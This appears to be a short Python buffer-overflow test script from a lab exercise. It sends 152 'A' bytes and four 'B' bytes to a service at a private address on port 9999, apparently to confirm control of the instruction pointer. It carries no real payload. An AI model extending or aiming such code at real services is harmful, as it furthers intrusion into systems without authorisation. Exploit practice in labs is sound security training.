#!/usr/bin/python3
import sys, socket

shellcode = b"A" * 152 + b"B" * 4
 
try: 
    soc = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    soc.connect(('10.10.1.129', 9999))
    pyload = shellcode
    soc.send(pyload)
    soc.close()
except:
    print("Error: Unable to establish connection with Server")
    sys.exit()
